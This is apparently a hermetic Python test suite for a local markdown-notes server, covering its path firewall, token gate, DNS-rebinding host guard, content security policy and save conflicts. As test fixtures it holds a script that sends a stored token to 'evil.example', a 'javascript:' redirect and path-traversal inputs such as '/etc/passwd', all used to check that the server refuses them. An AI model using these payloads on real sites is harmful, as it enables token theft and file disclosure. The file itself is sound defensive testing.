#!/usr/bin/env python3
"""test_kbserve.py — hermetic tests for kbserve (the server behind `mksite --static`).

Builds a throwaway md tree + site/ in a tmp dir (incl. symlinks escaping to a fake outside
folder), starts the real server on a free port, and drives the api over http:
path firewall · token gate · save + 409 on a changed file · grep · capture · host guard.
Touches nothing outside the tmp dir. Run: python3 tests/test_kbserve.py
"""
from __future__ import annotations

import json
import os
import shutil
import socket
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
from http.server import ThreadingHTTPServer
from pathlib import Path

TMP = Path(tempfile.mkdtemp(prefix="kbserve-test-"))
(TMP / "onething.toml").write_text('serve_names = ["notes.lan"]\nurl = "http://wiki.example:8020"\n'
                                '[areas]\nhome = "🏠"\nlearn = "🎓"\n')
os.environ.update(ONETHING_CONFIG=str(TMP / "onething.toml"), ONETHING_ROOT=str(TMP / "root"), ONETHING_WORK=str(TMP / "work"))
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "bin"))
import kbserve  # noqa: E402

PASS = FAIL = 0


def check(cond, msg):
    global PASS, FAIL
    if cond:
        PASS += 1
        print(f"  ✔ {msg}")
    else:
        FAIL += 1
        print(f"  ✗ FAIL {msg}")


def req(base, path, data=None, token=None, method=None, headers=None):
    h = {"Content-Type": "application/json", **(headers or {})}
    if token is not None:
        h["X-KB-Token"] = token
    r = urllib.request.Request(base + path, data=json.dumps(data).encode() if data is not None else None,
                               headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=5) as resp:
            body = resp.read()
            return resp.status, (json.loads(body) if path.startswith("/api/") else body)
    except urllib.error.HTTPError as e:
        body = e.read()
        try:
            return e.code, json.loads(body or b"{}")
        except ValueError:                                  # a static 404 is html, not json
            return e.code, body


def main():
    tmp = TMP
    go, site, outside = tmp / "root", tmp / "site", tmp / "outside"
    for d in (go / "home" / "ml", go / ".conf", go / "home" / "venv", site, outside):
        d.mkdir(parents=True)
    (go / "home" / "notes_home.md").write_text("# home\n- rag pipe notes\n- other\n")
    (go / "home" / "ml" / "rag.md").write_text("# RAG\nbi-encoder -> top 50 chunks\nRAG pipe again\n")
    (go / ".conf" / "week.md").write_text("# week\nrag pipe hidden\n")
    (go / "home" / "venv" / "x.md").write_text("rag pipe in venv\n")
    (go / "inbox.md").write_text("- old line\n")
    (outside / "secret.md").write_text("PII rag pipe\n")
    os.symlink(outside, go / "home" / "linked")                    # escaping dir symlink
    os.symlink(outside / "secret.md", go / "home" / "link.md")      # escaping file symlink
    (site / "index.html").write_text("<h1>home</h1>")
    tokf = tmp / "tok"
    tokf.write_text("s3cret\n")

    app = kbserve.App(site, go, tokf, None)
    sock = socket.socket(); sock.bind(("127.0.0.1", 0)); port = sock.getsockname()[1]; sock.close()
    srv = ThreadingHTTPServer(("127.0.0.1", port), kbserve.make_handler(app))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{port}"

    print("[static + ping]")
    st, body = req(base, "/index.html")
    check(st == 200 and b"home" in body, "serves the built tree")
    st, j = req(base, "/api/ping")
    check(st == 200 and j["edit"] is True and j["rag"] is False, "ping: edit on (token file present) · no meaning search")
    check(j.get("token") == "s3cret", "ping: same-machine client gets the token (browser storage wiped -> auto re-store)")
    for hdr in ("X-Forwarded-For", "Forwarded"):
        st, j = req(base, "/api/ping", headers={hdr: "203.0.113.9"})
        check("token" not in j and j["edit"] is True, f"ping: proxied ({hdr}) -> no token")
    for host in ("evil.example", "evil.example:8020", "notes.lan.evil.example"):
        st, j = req(base, "/api/ping", headers={"Host": host})
        check(st == 421 and "token" not in j, f"ping: Host {host} (DNS rebinding) -> 421, no token")
        st, j = req(base, "/api/grep?q=the", headers={"Host": host})
        check(st == 421 and "hits" not in j, f"grep: Host {host} -> 421, no hits (the notes were readable)")
    try:                                                    # the pages too, not only the api
        urllib.request.urlopen(urllib.request.Request(base + "/index.html", headers={"Host": "evil.example"}), timeout=5)
        check(False, "static page: foreign Host -> 421")
    except urllib.error.HTTPError as e:
        check(e.code == 421, "static page: foreign Host -> 421")
    hl = kbserve.host_local
    check(all(hl(h) for h in ("", "box", "box:8020", "localhost:8020", "127.0.0.1:8020",
                              "box.local:8020", "nas.lan", "notes.lan", "wiki.example:8020", "box.")),
          "host guard ok: none · one label · ip literal · local suffixes · configured names")
    check(not any(hl(h) for h in ("evil.example", "evil.example:8020", "notes.lan.evil.example", "local.evil.com",
                                  "localhost.evil.example")), "host guard refuses every other public dotted name")
    os.environ["ONETHING_HOSTS"] = "kb.example.org"
    check(hl("kb.example.org:8020") and not hl("evil.example"), "host guard: $ONETHING_HOSTS adds a name")
    del os.environ["ONETHING_HOSTS"]

    print("\n[malformed requests get an answer, never a dropped connection]")
    import http.client

    def raw(method, path, headers=None):
        c = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
        try:
            c.putrequest(method, path)
            for k, v in (headers or {}).items():
                c.putheader(k, v)
            c.endheaders()
            r = c.getresponse()
            return r.status, r.read()
        except Exception as e:                              # noqa: BLE001
            return 0, str(e).encode()
        finally:
            c.close()
    tokh = {"X-KB-Token": "s3cret", "Content-Type": "application/json"}
    for cl in ("abc", "-1"):
        st, _ = raw("POST", "/api/save", headers={**tokh, "Content-Length": cl})
        check(st == 400, f"Content-Length: {cl} -> 400 (got {st})")
    for bad in ({"p": 5, "text": "x", "mtime": "0"}, {"p": ["a"], "text": "x", "mtime": "0"}):
        st, j = req(base, "/api/save", data=bad, token="s3cret")
        check(st == 404, f"save p={bad['p']!r} -> 404 (got {st})")
    st, _ = raw("GET", "/api/src?p=a.md", headers={"X-KB-Token": "s\u00e9cret".encode().decode("latin-1")})
    check(st == 401, f"non-ascii token -> 401 (got {st})")
    st, j = req(base, "/api/ping")
    check(st == 200 and j.get("ok") == 1, "server still answers after the bad requests")
    (site / "404.html").write_text("<h1>built 404</h1>")
    st, body = raw("GET", "/nope/x.html")
    check(st == 404 and b"built 404" in body, "missing page -> the built 404.html with status 404")
    (site / "404.html").unlink()
    for host in ("notes.lan", "wiki.example:8020", "localhost:8020"):
        st, j = req(base, "/api/ping", headers={"Host": host})
        check(j.get("token") == "s3cret", f"ping: Host {host} (configured name) -> token")
    ok_h = kbserve.host_ok
    check(all(ok_h(h) for h in ("localhost", "localhost:8020", "127.0.0.1:8020", "[::1]:8020", "notes.lan", "wiki.example:8020")),
          "host ok: localhost · loopback ip · v6 · serve_names · host of url")
    check(not any(ok_h(h) for h in ("", "evil.example", "8.8.8.8:8020", "lan")), "host refused: empty · other names · foreign ip")
    check(kbserve.is_own_addr("127.0.0.1") and kbserve.is_own_addr("::ffff:127.0.0.1"), "own addr: loopback (+ v4-mapped)")
    check(not kbserve.is_own_addr("8.8.8.8") and not kbserve.is_own_addr("192.0.2.7"), "own addr: foreign IPs refused")
    st, j = req(base, "/api/rag?q=anything")
    check(st == 503, "rag: no plugin brings a meaning search -> 503")

    print("\n[hardening]")
    check(not any(kbserve.is_own_addr(h) for h in ("localhost", "evil.local", "mybox", "", "127.0.0.1.nip.io")),
          "own addr: a name is never resolved (bind('localhost') succeeds, so a rebinding name passed as own)")
    for hd, why in (({"Origin": "http://evil.example"}, "foreign Origin"), ({"Sec-Fetch-Site": "cross-site"}, "Sec-Fetch-Site cross-site"),
                    ({"Sec-Fetch-Site": "same-site"}, "Sec-Fetch-Site same-site")):
        st, j = req(base, "/api/ping", headers=hd)
        check(st == 200 and "token" not in j, f"ping: {why} -> no token")
    st, j = req(base, "/api/ping", headers={"Origin": base, "Sec-Fetch-Site": "same-origin"})
    check(j.get("token") == "s3cret", "ping: own Origin + same-origin -> token (same machine)")
    r0 = urllib.request.urlopen(base + "/index.html", timeout=5)
    check(r0.headers.get("X-Content-Type-Options") == "nosniff" and r0.headers.get("X-Frame-Options") == "SAMEORIGIN"
          and r0.headers.get("Referrer-Policy") == "same-origin", "pages: nosniff · no foreign framing · no path in the Referer")

    print("\n[content security policy: scripts by hash]")
    import base64, hashlib
    import csp, kitconf
    sha = lambda js: "'sha256-" + base64.b64encode(hashlib.sha256(js.encode()).digest()).decode() + "'"
    T1 = 'var palette=__md_get("__palette");if(palette&&palette.color){}'
    T2 = lambda up: f'__md_scope=new URL("{up}",location),__md_hash=e=>e'
    EVIL, RED = 'new Image().src="//evil.example/?t="+localStorage.kb_token', 'location.replace("AGENTS.html"+location.hash)'
    head = lambda up, t1=T1: f"<html><head><script>{T2(up)}</script></head><body><script>{t1}</script>"
    pages = {"404.html": head("/"), "garden/note.html": head("..") + f'<script>{EVIL}</script><script type="application/json">{{}}</script><script>{RED}</script>',
             "garden/deep/index.html": head("../.."), "work/a/mock/p.html": f"<script>{EVIL}</script>",
             "work/a/mock/from_md.html": head("../../..") + f"<script>{EVIL}</script>", "work/a/b/mock/p.html": f"<script>{EVIL}</script>"}
    for rel, txt in pages.items():
        (site / rel).parent.mkdir(parents=True, exist_ok=True)
        (site / rel).write_text(txt)
    pub0, kitconf.HTML_PUBLISH = kitconf.HTML_PUBLISH, ["work/*/mock"]
    hdr = lambda path, name="Content-Security-Policy": urllib.request.urlopen(base + path, timeout=5).headers.get(name)
    ssrc = lambda path: next(d for d in hdr(path).split("; ") if d.startswith("script-src ")).split()[1:]
    s = ssrc("/garden/note.html")
    check(set(s) == {"'self'", sha(T1), sha(T2("..")), sha(RED)}, f"note page: own + theme scripts by hash, a slipped-in script gets none, no unsafe-inline ({len(s)} sources)")
    check(sha(T2("../..")) in ssrc("/garden/deep/"), "a folder url -> its index.html's policy")
    check("'unsafe-inline'" in ssrc("/work/a/mock/p.html"), "html_publish folder: your own html keeps inline scripts")
    for path, why in (("/work/a/mock/from_md.html", "a note rendered into that folder"), ("/work/a/b/mock/p.html", "`*` = one folder level")):
        check("'unsafe-inline'" not in ssrc(path) and sha(EVIL) not in ssrc(path), f"... but not {why}")
    try:
        urllib.request.urlopen(base + "/nope.html", timeout=5); h404 = ""
    except urllib.error.HTTPError as e:
        h404 = e.headers.get("Content-Security-Policy", "")
    check(sha(T2("/")) in h404, "the 404 page carries its own policy")
    check(hdr("/api/ping") is None, "json replies carry none")
    T9 = T1 + "/* v2 */"
    for rel, want in (("garden/note.html", False), ("404.html", True)):          # theme upgrade, page first, then 404.html
        (site / rel).write_text(head(".." if "note" in rel else "/", T9))
        os.utime(site / rel, ns=(time.time_ns() + 9_000_000_000,) * 2)
        check((sha(T9) in ssrc("/garden/note.html")) is want, f"theme upgrade, {rel} rebuilt -> {'allowed' if want else 'still strict (the old 404.html does not know it)'}")
    for bad in ('__md_scope=new URL("//evil.example",location),x=1', 'location.replace("javascript:alert(1)")', RED + ";" + EVIL, T1 + ";" + EVIL):
        check(sha(bad) not in csp.policy(f"<script>{bad}</script>", csp.theme_scripts(head("/"))), f"look-alike not trusted: {bad[:44]}")
    src = (Path(kbserve.__file__).resolve().parent.parent / "site" / "hooks" / "kb_md.py").read_text(encoding="utf-8").split("\n")
    i, hook = next(i for i, l in enumerate(src) if l.startswith("_OWN_JS")), {}
    exec("import re\n" + next(l for l in src if l.startswith("_SAFE_URL")) + "\n" + "\n".join(src[i:i + 2]), hook)
    check(hook["_OWN_JS"].pattern == csp.OWN_JS.pattern, "redirect shape = the markdown hook's (one rule, two copies)")
    app.csp_mode = "report"
    check(hdr("/garden/note.html") is None and "script-src" in hdr("/garden/note.html", "Content-Security-Policy-Report-Only"), "ONETHING_CSP=report -> report-only header")
    app.csp_mode = "off"
    check(hdr("/garden/note.html") is None, "ONETHING_CSP=off -> no header")
    app.csp_mode, kitconf.HTML_PUBLISH = "enforce", pub0
    st, j = req(base, "/api/grep?q=" + "a" * (kbserve.MAX_Q + 1))
    check(st == 400, f"grep: q > {kbserve.MAX_Q} chars -> 400")
    for _ in range(4):
        app.busy.acquire()
    acq0 = app.busy.acquire
    app.busy.acquire = lambda timeout=None: acq0(timeout=0.05)
    st, j = req(base, "/api/grep?q=rag%20pipe")
    check(st == 503, "grep: 4 already running -> 503 busy, not a 5th walk of the tree")
    del app.busy.acquire
    for _ in range(4):
        app.busy.release()
    st, j = req(base, "/api/grep?q=rag%20pipe")
    check(st == 200 and j["hits"], "grep: slots free again -> 200")
    hto = kbserve.make_handler(app).timeout
    check(bool(hto) and hto <= 60, "handler has a socket timeout (an idle client no longer pins a thread)")
    wp = go / "home" / "wipe.md"; wp.write_text("# keep me\n"); os.chmod(wp, 0o600)
    mt = kbserve.mtime_ns(wp)
    for empty in ("", "\n", "  \n\n"):
        st, j = req(base, "/api/save", {"p": "home/wipe.md", "text": empty, "mtime": mt}, token="s3cret")
        check(st == 400 and wp.read_text() == "# keep me\n", f"save: {empty!r} on a non-empty md -> 400, untouched")
    planted = go / "home" / ".wipe.md.kbsave~"; os.symlink(outside / "secret.md", planted)   # the old fixed temp name, as a trap
    st, j = req(base, "/api/save", {"p": "home/wipe.md", "text": "# kept\n", "mtime": mt}, token="s3cret")
    check(st == 200 and wp.read_text() == "# kept\n" and (outside / "secret.md").read_text() == "PII rag pipe\n",
          "save: a planted temp-name symlink is not followed (outside file untouched)")
    check(wp.stat().st_mode & 0o777 == 0o600, "save: keeps the file's mode (0600 stays 0600)")
    planted.unlink()
    check(not [x for x in (go / "home").glob(".*kbsave~")], "save: no temp file left")
    st, j = req(base, "/api/save", {"p": "home/wipe.md", "text": "", "mtime": kbserve.mtime_ns(wp), "force": True}, token="s3cret")
    check(st == 200 and wp.read_text() == "", "save: force:true = empty on purpose")
    wp.unlink()

    print("\n[path firewall]")
    for bad in ["home/link.md", "home/linked/secret.md", "../outside/secret.md", "/etc/passwd", ".conf/week.md",
                "home/venv/x.md", "home/notes_home.txt", "home/missing.md", "home/../../outside/secret.md"]:
        check(kbserve.safe_md(go, bad) is None, f"refused: {bad}")
    check(kbserve.safe_md(go, "home/ml/rag.md") is not None, "allowed: home/ml/rag.md")

    print("\n[token gate]")
    st, _ = req(base, "/api/src?p=home/ml/rag.md")
    check(st == 401, "src without token -> 401")
    st, _ = req(base, "/api/src?p=home/ml/rag.md", token="wrong")
    check(st == 401, "src with wrong token -> 401")
    st, _ = req(base, "/api/save", {"p": "home/ml/rag.md", "text": "x", "mtime": "0"}, token="")
    check(st == 401, "save without token -> 401")
    st, j = req(base, "/api/src?p=home/link.md", token="s3cret")
    check(st == 404, "src through a symlink -> 404 even with token")

    print("\n[save · conflict]")
    st, j = req(base, "/api/src?p=home/ml/rag.md", token="s3cret")
    check(st == 200 and j["text"].startswith("# RAG"), "src returns the raw md")
    new = j["text"] + "- added from the browser\n"
    st, s = req(base, "/api/save", {"p": "home/ml/rag.md", "text": new, "mtime": j["mtime"]}, token="s3cret")
    check(st == 200 and (go / "home/ml/rag.md").read_text() == new, "save writes the md")
    check(not list((go / "home" / "ml").glob(".*kbsave~")), "no temp file left behind")
    check(app.builder.want.is_set(), "save requests a rebuild")
    time.sleep(0.01)
    (go / "home/ml/rag.md").write_text(new + "- edited elsewhere (sync tool)\n")   # changed underneath
    st, c = req(base, "/api/save", {"p": "home/ml/rag.md", "text": new + "- mine\n", "mtime": s["mtime"]}, token="s3cret")
    check(st == 409 and "elsewhere" in c["text"], "stale mtime -> 409 with the disk version")
    check("mine" not in (go / "home/ml/rag.md").read_text(), "409 left the file untouched")
    st, _ = req(base, "/api/save", {"p": "home/link.md", "text": "pwn", "mtime": "0"}, token="s3cret")
    check(st == 404 and "pwn" not in (outside / "secret.md").read_text(), "save through a symlink refused (outside folder safe)")
    app.builder.building, b0 = True, app.builder.build      # a build is mid-flight (staged the old text)
    st, j = req(base, "/api/src?p=home/ml/rag.md", token="s3cret")
    st, s = req(base, "/api/save", {"p": "home/ml/rag.md", "text": j["text"], "mtime": j["mtime"]}, token="s3cret")
    app.builder.building = False
    check(st == 200 and s["build"] == b0 + 1, "save mid-build -> client waits past the in-flight build (no stale reload)")

    print("\n[a save can be undone]")
    f5, saves = go / "home" / "ml" / "undo.md", app.journal.path.with_name(app.journal.path.name + ".saves")
    A, B5 = b"# a\r\n- caf\xc3\xa9 \xff raw byte\n- keep\n", "# a\n- my big rewrite\n"       # CRLF + a non-utf-8 byte: back = the same bytes
    f5.write_bytes(A)
    save5 = lambda text: req(base, "/api/save", {"p": "home/ml/undo.md", "text": text, "mtime": kbserve.mtime_ns(f5)}, token="s3cret")  # noqa: E731
    undo5 = lambda i: req(base, "/api/item", {"op": "undo", "id": i}, token="s3cret")  # noqa: E731
    st, s = save5(B5)
    check(st == 200 and s.get("id") and f5.read_text() == B5, "save answers with an undo id")
    check(list(saves.glob("*.md")) and all(b.stat().st_mode & 0o777 == 0o600 for b in saves.glob("*.md")) and saves.stat().st_mode & 0o777 == 0o700
          and not saves.is_relative_to(go), "previous text kept outside the notes · 0600 in a 0700 folder")
    check(req(base, "/api/item", {"op": "undo", "id": s["id"]})[0] == 401 and f5.read_text() == B5, "undo without the token -> 401")
    check(undo5(s["id"])[0] == 200 and f5.read_bytes() == A, "undo -> byte for byte the old file")
    check(undo5(s["id"])[0] == 409 and f5.read_bytes() == A, "undo twice -> 409")
    st, s = save5(B5)
    f5.write_text(B5 + "- a line since\n")
    st, u = undo5(s["id"])
    check(st == 409 and "changed after" in u["err"] and f5.read_text().endswith("a line since\n"), "a newer line -> 409, nothing lost")
    check(save5(f5.read_text())[1].get("id") is None, "same text saved -> nothing to undo")
    real_fsync = os.fsync                                                 # another tool writes while our temp file is flushed
    def slow(fd):
        real_fsync(fd); os.fsync = real_fsync; time.sleep(0.01); f5.write_text("# other tool\n")
    os.fsync = slow
    try:
        st, c = save5("# mine\n")
    finally:
        os.fsync = real_fsync
    check(st == 409 and c["text"] == "# other tool\n" and f5.read_text() == "# other tool\n" and not list(f5.parent.glob(".*kbsave~")),
          f"written between the mtime check and the swap -> 409, not overwritten ({st})")
    n_max, kbserve.kbitems.SAVES_MAX = kbserve.kbitems.SAVES_MAX, 3
    try:
        for i in range(6):
            save5(f"# v{i}\n")
        check(len(list(saves.glob("*.md"))) == 3, "only the newest SAVES_MAX are kept")
    finally:
        kbserve.kbitems.SAVES_MAX = n_max
    f5.unlink()

    print("\n[capture · concurrent]")
    import concurrent.futures as cf
    base_sc = (go / "inbox.md").read_text()
    with cf.ThreadPoolExecutor(8) as ex:
        list(ex.map(lambda i: req(base, "/api/capture", {"text": f"burst {i}"}, token="s3cret"), range(16)))
    sc = (go / "inbox.md").read_text()
    check(all(f"- burst {i}\n" in sc for i in range(16)), "16 parallel captures -> none lost")
    (go / "inbox.md").write_text(base_sc)

    print("\n[grep]")
    st, j = req(base, "/api/grep?q=RAG%20pipe")
    srcs = {h["s"] for h in j["hits"]}
    check(st == 200 and {"home/ml/rag.md", "home/notes_home.md"} <= srcs, "grep: all tokens on 1 line, case-insensitive")
    check(not srcs & {".conf/week.md", "home/venv/x.md", "home/link.md", "home/linked/secret.md"},
          "grep skips dot-dirs, venv + symlinks (nothing outside the tree)")
    check(any(h["u"] == "home/ml/rag.html" and h["n"] == 3 for h in j["hits"]), "hit carries html url + line no")
    st, j = req(base, "/api/grep?q=rag&under=home/ml")
    check(j["hits"] and all(h["s"].startswith("home/ml/") for h in j["hits"]), "grep: `under` = area scope")

    print("\n[capture]")
    st, _ = req(base, "/api/capture", {"text": "idea from the phone\nsecond line"}, token="s3cret")
    sc = (go / "inbox.md").read_text()
    check(st == 200 and sc == "- old line\n- idea from the phone\n    second line\n", "capture appends a bullet to inbox.md")
    st, _ = req(base, "/api/capture", {"text": "x"})
    check(st == 401, "capture without token -> 401")
    # a blank line inside a capture was once written as a spaces-only line: todo parsers split the item there
    (go / "inbox.md").write_text("")
    st, _ = req(base, "/api/capture", {"text": "para one\n\n   \npara two"}, token="s3cret")
    cap = (go / "inbox.md").read_text()
    check(st == 200 and cap == "- para one\n    ·\n    ·\n    para two\n" and not any(l != "" and not l.strip() for l in cap.split("\n")),
          f"multi-line capture: blank lines become `·`, no spaces-only line ({cap!r})")
    # /api/save once checked the mtime OUTSIDE the write lock, so an item patch landing between check and write was
    # overwritten. Replay: right after save reads the mtime, a second writer (read-modify-write under app.wlock) arrives.
    race = go / "home" / "race.md"
    race.write_text("# race\n\n- line\n")
    mt0, fired, done = kbserve.mtime_ns, [], threading.Event()

    def patch():
        with app.wlock:
            race.write_text(race.read_text() + "- PATCH by the other writer\n")
        done.set()

    def mt(p):
        m = mt0(p)
        if Path(p).name == "race.md" and not fired:
            fired.append(1)
            threading.Thread(target=patch, daemon=True).start()
            done.wait(0.5)                                               # unlocked check: the patch gets in here, unseen
        return m
    kbserve.mtime_ns = mt
    try:
        st, _ = req(base, "/api/save", data={"p": "home/race.md", "text": "# race\n\n- line SAVED\n", "mtime": mt0(race)}, token="s3cret")
    finally:
        kbserve.mtime_ns = mt0
    done.wait(3)
    rt = race.read_text()
    race.unlink()
    check(st == 200 and fired and "SAVED" in rt and "PATCH by the other writer" in rt,
          f"save: mtime check + write under one lock, a writer arriving in between waits, nothing lost ({rt!r})")
    (go / "inbox.md").write_text("- last line, no newline")              # some editors save without the final \n
    st, j = req(base, "/api/capture", {"text": "next"}, token="s3cret")
    check(st == 200 and (go / "inbox.md").read_text() == "- last line, no newline\n- next\n", "capture always starts on a new line")
    for bad in ("home/ml/rag.md", "../x.md", "notes.md"):
        st, _ = req(base, "/api/capture", {"text": "x", "to": bad}, token="s3cret")
        check(st == 400, f"capture target outside the inbox shortlist refused: {bad}")
    app.inboxes, was = ("scrap.md", "two.md"), app.inboxes               # `inboxes` in onething.toml
    (go / "scrap.md").write_text(""); (go / "two.md").write_text("")
    st1, j1 = req(base, "/api/capture", {"text": "a"}, token="s3cret")
    st2, j2 = req(base, "/api/capture", {"text": "b", "to": "two.md"}, token="s3cret")
    st3, _ = req(base, "/api/capture", {"text": "c", "to": "inbox.md"}, token="s3cret")
    check((st1, st2, st3) == (200, 200, 400) and "- a" in (go / "scrap.md").read_text() and "- b" in (go / "two.md").read_text(),
          "own inbox list: the first is the default, another by name, the old name is refused")
    app.inboxes = was

    print("\n[edit off]")
    tokf.unlink()
    st, j = req(base, "/api/ping")
    check(j["edit"] is False and "token" not in j, "no token file -> edit off (live, no restart)")
    st, _ = req(base, "/api/save", {"p": "home/ml/rag.md", "text": "x", "mtime": "0"}, token="")
    check(st == 401, "... and save refused")

    print("\n[watcher]")
    b = kbserve.Builder(go, None)
    snap = b.scan()
    (go / "home" / "new.md").write_text("# new\n")
    check(b.scan() != snap, "watcher sees a new md (another editor -> rebuild)")
    (go / "home" / "venv" / "y.md").write_text("x")
    snap = b.scan(); (go / "home" / "venv" / "z.md").write_text("x")
    check(b.scan() == snap, "... but not venv noise")

    print("\n[watcher settle]")
    b = kbserve.Builder(go, None, max_wait=60)
    md = go / "home" / "burst.md"
    check(b.tick(0) is False, "clean tree -> no build")
    md.write_text("1"); check(b.tick(10) is False, "1st sight of a change -> wait 1 poll")
    md.write_text("22"); check(b.tick(20) is False, "still changing -> wait")
    check(b.tick(30) is True, "quiet for 1 poll -> build")
    b.snap = b.scan()                                 # = what _run does at build start
    check(b.tick(40) is False, "built state -> no rebuild")
    for i, t in enumerate(range(50, 120, 10)):        # autosave every poll, never quiet
        md.write_text("x" * (i + 3))
        hit = b.tick(t)
        if hit:
            break
    check(hit and t == 110, f"never quiet -> builds anyway at max_wait (t={t})")
    b.building = True
    md.write_text("during build")
    check(b.tick(200) is False, "no tick decision while building")

    print("\n[post hook]")
    mark = tmp / "post.ran"
    b = kbserve.Builder(go, ["true"], debounce=0.05, poll=3600, post=[["false"], ["/nope/not-there"], ["touch", str(mark)]])
    b.start(); b.request()
    for _ in range(100):
        if mark.exists():
            break
        time.sleep(0.05)
    check(mark.exists() and b.build == 1 and b.rc == 0, "commands run after a build · one that fails or does not exist stops neither the others nor the build")

    print("\n[vendored copies · urls]")
    (go / "pr" / "tool").mkdir(parents=True)
    (go / "pr" / "tool" / ".git").mkdir()
    (go / "pr" / "app" / "tool").mkdir(parents=True)
    (go / "pr" / "app" / "tool" / "copy.md").write_text("# vendored copy\n")
    check(kbserve.vendored(go, "pr/app/tool/copy.md") and not kbserve.vendored(go, "pr/tool/x.md"),
          "a copy of a kit that is its own repo is skipped, the original is not")
    check("pr/app/tool/copy.md" not in set(kbserve.walk_md(go)), "walk_md skips the vendored copy")
    check(kbserve.html_url("a/b.md") == "a/b.html" and kbserve.html_url("a/README.md") == "a/index.html"
          and kbserve.html_url("README.md") == "index.html", "html_url: md -> html · README -> index")

    srv.shutdown()
    shutil.rmtree(tmp, ignore_errors=True)
    print(f"\n{'=' * 40}\n{PASS} passed, {FAIL} failed")
    return 1 if FAIL else 0


if __name__ == "__main__":
    sys.exit(main())
